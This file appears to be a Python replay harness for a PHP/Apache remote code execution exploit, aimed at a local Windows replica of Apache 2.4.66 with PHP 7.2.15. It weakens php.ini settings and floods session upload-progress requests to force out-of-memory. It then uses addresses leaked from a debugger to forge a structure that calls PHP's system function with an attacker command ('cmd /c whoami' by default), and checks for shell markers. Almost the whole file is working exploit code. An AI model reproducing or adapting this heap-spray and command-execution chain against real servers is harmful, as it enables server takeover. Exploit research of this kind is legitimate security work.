"""Exact local replay of poc/s3g.ps1 against the replica Apache/PHP build."""
import argparse
import os
import re
import socket
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
REPLICA = os.environ.get(
    "PHP2SHELL_REPLICA",
    os.path.join(os.path.expanduser("~"), "Desktop", "php2shell-replica"),
)
APACHE = os.path.join(REPLICA, "Apache24-2466", "Apache24")
HTTPD = os.path.join(APACHE, "bin", "httpd.exe")
CONF = os.path.join(HERE, "tmp_apache_2466.conf")
PHP_INI = os.path.join(REPLICA, "php-7.2.15-win32-vc15-x86", "php.ini")
LOG = os.path.join(APACHE, "logs", "error.log")


def set_ini(values):
    with open(PHP_INI, "r", encoding="latin1") as f:
        lines = f.read().splitlines()
    out = []
    seen = set()
    keys = set(values)
    for line in lines:
        m = re.match(r"\s*([A-Za-z0-9_.]+)\s*=", line)
        if m and m.group(1) in keys:
            k = m.group(1)
            if k in seen:
                continue
            out.append("%s = %s" % (k, values[k]))
            seen.add(k)
        else:
            out.append(line)
    for k, v in values.items():
        if k not in seen:
            out.append("%s = %s" % (k, v))
    with open(PHP_INI, "w", encoding="latin1", newline="\n") as f:
        f.write("\n".join(out) + "\n")


def stop_httpd():
    subprocess.run(
        ["powershell", "-NoProfile", "-Command",
         "Get-Process httpd -ErrorAction SilentlyContinue | Stop-Process -Force"],
        capture_output=True, text=True,
    )
    time.sleep(1.2)


def start_httpd():
    subprocess.Popen(
        [HTTPD, "-d", APACHE.replace("\\", "/"), "-f", CONF],
        cwd=APACHE, creationflags=0x08000000,
    )
    for _ in range(50):
        time.sleep(0.2)
        try:
            s = socket.create_connection(("127.0.0.1", 8080), timeout=1)
            s.sendall(b"GET /trig.php HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
            data = s.recv(200)
            s.close()
            if data:
                return True
        except OSError:
            pass
    return False


def child_pid():
    ps = (
        "Get-CimInstance Win32_Process -Filter \"Name='httpd.exe'\" | "
        "ForEach-Object { \"{0} {1}\" -f $_.ProcessId, $_.ParentProcessId }"
    )
    out = subprocess.run(
        ["powershell", "-NoProfile", "-Command", ps],
        capture_output=True, text=True, errors="replace",
    )
    rows = []
    for line in out.stdout.splitlines():
        parts = line.split()
        if len(parts) == 2 and parts[0].isdigit() and parts[1].isdigit():
            rows.append((int(parts[0]), int(parts[1])))
    parents = {p for p, _ in rows}
    for pid, ppid in rows:
        if ppid in parents:
            return pid
    return 0


def chunk_write(sock, data):
    sock.sendall(("%X\r\n" % len(data)).encode())
    sock.sendall(data)
    sock.sendall(b"\r\n")


def recv_until_close(sock, limit=200000):
    out = bytearray()
    while len(out) < limit:
        try:
            b = sock.recv(65536)
        except OSError:
            break
        if not b:
            break
        out += b
    return bytes(out)


def producer(path, sname, sid, big, fillers):
    boundary = ("o_" + os.urandom(4).hex()).encode()
    s = socket.create_connection(("127.0.0.1", 8080), timeout=900)
    s.settimeout(900)
    hdr = (
        b"POST " + path.encode() + b" HTTP/1.1\r\n"
        b"Host: 127.0.0.1\r\n"
        b"Content-Type: multipart/form-data; boundary=" + boundary + b"\r\n"
        b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
    )
    s.sendall(hdr)
    for i in range(fillers):
        chunk_write(
            s,
            b"--" + boundary + b"\r\nContent-Disposition: form-data; name=\"f"
            + ("%04d" % i).encode() + b"\"\r\n\r\nx\r\n",
        )
    chunk_write(
        s,
        b"--" + boundary + b"\r\nContent-Disposition: form-data; name=\""
        + sname + b"\"\r\n\r\n" + sid + b"\r\n",
    )
    chunk_write(
        s,
        b"--" + boundary + b"\r\nContent-Disposition: form-data; "
        b"name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nprogress\r\n",
    )
    chunk_write(
        s,
        b"--" + boundary + b"\r\nContent-Disposition: form-data; "
        b"name=\"z\"; filename=\"z.txt\"\r\nContent-Type: application/octet-stream\r\n\r\nX\r\n",
    )
    chunk_write(
        s,
        b"--" + boundary + b"\r\nContent-Disposition: form-data; name=\"big\"\r\n\r\n",
    )
    block = b"B" * 65536
    left = big
    while left > 0:
        n = min(left, len(block))
        chunk_write(s, block if n == len(block) else block[:n])
        left -= n
    chunk_write(s, b"\r\n--" + boundary + b"--\r\n")
    s.sendall(b"0\r\n\r\n")
    raw = recv_until_close(s)
    s.close()
    return raw


def make_carrier(S, zif, cmd, ref_off=0x98):
    v = bytearray(175)

    def p32(off, x):
        struct.pack_into("<I", v, off, x & 0xFFFFFFFF)

    p32(0x00, 1)
    p32(0x04, 7)
    p32(0x08, 0x10)
    p32(0x0C, 0xFFFFFFF8)
    p32(0x10, S + 0x30)
    p32(0x14, 1)
    p32(0x18, 1)
    p32(0x1C, 8)
    p32(0x20, 0)
    p32(0x24, 0)
    p32(0x28, zif)
    p32(0x4C, 1)
    p32(0x60, S + 0x70)
    p32(0x68, 6)
    p32(0x70, 1)
    p32(0x74, 6)
    p32(0x78, 0)
    p32(0x7C, len(cmd))
    v[0x80:0x80 + len(cmd)] = cmd
    p32(ref_off, 1)
    p32(ref_off + 4, 0x0A)
    p32(ref_off + 8, S)
    p32(ref_off + 12, 0)
    p32(ref_off + 16, 0x1407)
    return bytes(v)


def consumer(path, sname, sid, carrier, n):
    boundary = ("k_" + os.urandom(4).hex()).encode()
    body = bytearray()
    for i in range(n):
        body += (
            b"--" + boundary + b"\r\nContent-Disposition: form-data; name=\"ref"
            + ("%05d" % i).encode() + b"\"\r\n\r\n" + carrier + b"\r\n"
        )
    body += (
        b"--" + boundary + b"\r\nContent-Disposition: form-data; name=\""
        + sname + b"\"\r\n\r\n" + sid + b"\r\n"
    )
    body += (
        b"--" + boundary + b"\r\nContent-Disposition: form-data; "
        b"name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\nprogress\r\n"
    )
    body += b"--" + boundary + b"--\r\n"
    s = socket.create_connection(("127.0.0.1", 8080), timeout=60)
    s.settimeout(60)
    hdr = (
        b"POST " + path.encode() + b" HTTP/1.1\r\nHost: 127.0.0.1\r\n"
        b"Content-Type: multipart/form-data; boundary=" + boundary + b"\r\n"
        b"Content-Length: " + str(len(body)).encode()
        + b"\r\nConnection: close\r\n\r\n"
    )
    s.sendall(hdr + body)
    raw = recv_until_close(s)
    s.close()
    return raw


def wait_log(path, pattern, timeout):
    rx = re.compile(pattern, re.S | re.M)
    end = time.time() + timeout
    while time.time() < end:
        try:
            s = open(path, "rb").read().decode("latin1")
            if rx.search(s):
                return s
        except OSError:
            pass
        time.sleep(0.40)
    try:
        return open(path, "rb").read().decode("latin1")
    except OSError:
        return ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--path", default="/cons/trig.php")
    ap.add_argument("--sname-len", type=int, default=8000)
    ap.add_argument("--session-name", default="")
    ap.add_argument("--fillers", type=int, default=1001)
    ap.add_argument("--big", type=int, default=7300000)
    ap.add_argument("--n", type=int, default=4000)
    ap.add_argument("--vlen", type=int, default=175)
    ap.add_argument("--sid", default="stagesid0123456789abcdefgh")
    ap.add_argument("--cons-sid", default="consumersid0123456789abcde")
    ap.add_argument("--cmd", default="cmd /c whoami>..\\t")
    ap.add_argument("--log", default=os.path.join(HERE, "old_exact.out.txt"))
    ap.add_argument("--secs", type=float, default=40.0)
    ap.add_argument("--max-input-vars", type=int, default=1000)
    ap.add_argument("--memory-limit", default="128M")
    ap.add_argument("--no-restart", action="store_true")
    a = ap.parse_args()
    cmd = a.cmd.encode("ascii")
    if a.vlen != 175 or len(cmd) > 23:
        raise SystemExit("bad vlen/cmd")

    session_name = a.session_name or ("A" * a.sname_len)
    set_ini({
        "session.use_strict_mode": "0",
        "memory_limit": "128M",
        "post_max_size": "8M",
        "upload_max_filesize": "2M",
        "max_input_vars": str(a.max_input_vars),
        "session.name": session_name,
        "session.sid_length": "26",
        "session.upload_progress.enabled": "1",
        "session.sid_bits_per_character": "5",
    })
    print("CONF", CONF, "APACHE", APACHE, flush=True)
    if not a.no_restart:
        stop_httpd()
        if not start_httpd():
            print("START_FAIL", flush=True)
            return 2
    child = child_pid()
    print("CHILD", child, flush=True)
    if not child:
        return 2
    try:
        os.remove(a.log)
    except OSError:
        pass
    try:
        os.remove(os.path.join(REPLICA, "t"))
    except OSError:
        pass
    try:
        os.makedirs(os.path.join(REPLICA, "tmp"), exist_ok=True)
    except OSError:
        pass
    with open(a.log, "wb") as fo:
        dbg = subprocess.Popen(
            [sys.executable, os.path.join(HERE, "dbg_rearm.py"),
             str(child), str(a.secs)],
            stdout=fo, stderr=subprocess.STDOUT,
        )
        time.sleep(2.2)
        sname = session_name.encode()
        t0 = time.time()
        prod = producer(a.path, sname, a.sid.encode(), a.big, a.fillers)
        print("PROD", len(prod), round(time.time() - t0, 2), prod[:160], flush=True)
        time.sleep(0.05)
        dbgtxt = wait_log(
            a.log, r"OOM#1.*", 12,
        )
        mc = re.findall(r"main_chunk=0x([0-9a-fA-F]+)", dbgtxt)
        bm = re.findall(r"php7ts\.dll base=0x([0-9a-fA-F]+)", dbgtxt)
        em = re.findall(r"E8=0x([0-9a-fA-F]+)", dbgtxt)
        if not mc or not bm:
            print("PARSE_FAIL", flush=True)
            print(dbgtxt[-2000:], flush=True)
            return 2
        chunk = int(mc[-1], 16)
        base = int(bm[-1], 16)
        e8 = int(em[-1], 16) if em else chunk + 0x969A8
        ref_off = ((e8 & 0xFFF) - 0x10) % 0xC0
        if ref_off < 0:
            ref_off += 0xC0
        S = (e8 - ref_off) & 0xFFFFFFFF
        zif = (base + 0x1C9050) & 0xFFFFFFFF
        print(
            "LAYOUT chunk=0x%x E8=0x%x S=0x%x ref_off=0x%x ZIF=0x%x" % (chunk, e8, S, ref_off, zif),
            flush=True,
        )
        carrier = make_carrier(S, zif, cmd, ref_off)
        t1 = time.time()
        cons = consumer(
            a.path, sname, a.cons_sid.encode(), carrier, a.n,
        )
        print("CONS", len(cons), round(time.time() - t1, 2), cons[:200], flush=True)
        time.sleep(2.0)
        debug_at_cons = open(a.log, "rb").read().decode("latin1")
        if "ZIF_SYSTEM" in debug_at_cons:
            print("CONS_ZIF_SEEN", flush=True)
        else:
            print("CONS_NO_ZIF", flush=True)
        try:
            dbg.wait(timeout=a.secs + 8)
        except subprocess.TimeoutExpired:
            dbg.kill()
    txt = open(a.log, "rb").read().decode("latin1")
    print("MARKERS", flush=True)
    for pat in (
        r"S_OPEN.*", r"OOM#1.*", r"ZIF_SYSTEM.*", r"PHP_EXEC_EX.*",
        r"PANIC#1.*", r"EXC code=.*", r"EXIT_PROCESS.*",
    ):
        for line in re.findall(pat, txt):
            print(" ", line, flush=True)
    markers = [
        os.path.join(REPLICA, "r18"),
        os.path.join(APACHE, "r18"),
        os.path.join(APACHE, "bin", "r18"),
        os.path.join(APACHE, "htdocs", "r18"),
        os.path.join(ROOT, "r18"),
    ]
    for marker in markers:
        if os.path.exists(marker):
            print("SHELL MARKER", marker, open(marker, "rb").read(), flush=True)
            break
    else:
        print("NO_MARKER", markers, flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
